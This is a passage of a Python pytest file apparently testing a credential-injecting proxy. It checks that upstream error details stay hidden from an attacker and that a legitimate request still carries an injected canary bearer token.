    """Exception text never reaches the attacker: only a code and the exception type."""
    resp = raw_request(arena.kh.port, build("GET", "/svc/redteam-echo/v1/badstatus?enc=raw",
                                            {"X-Keyhole-Lease": arena.lease}))
    assert status_of(resp) == 502
    body = json.loads(resp.split(b"\r\n\r\n", 1)[1])
    assert body["error"] == "upstream_error"
    assert body["message"] in ("upstream request failed: BadStatusLine", "upstream request failed: RemoteDisconnected")


def test_redteam_live_http_client_roundtrip_still_works(arena: Arena):
    """The hardening must not break the legitimate path: a normal request goes through with the credential."""
    conn = http.client.HTTPConnection("127.0.0.1", arena.kh.port, timeout=5)
    try:
        conn.request("POST", "/svc/redteam-echo/v1/ok?page=2", body=b"{}",
                     headers={"X-Keyhole-Lease": arena.lease, "Content-Type": "application/json"})
        resp = conn.getresponse()
        assert resp.status == 200
        assert json.loads(resp.read()) == {"ok": True}
    finally:
        conn.close()
    last = arena.echo.snapshot()[-1]
    assert last["headers"]["authorization"] == f"Bearer {CANARY}"
    assert last["wire_path"] == "/v1/ok?page=2"
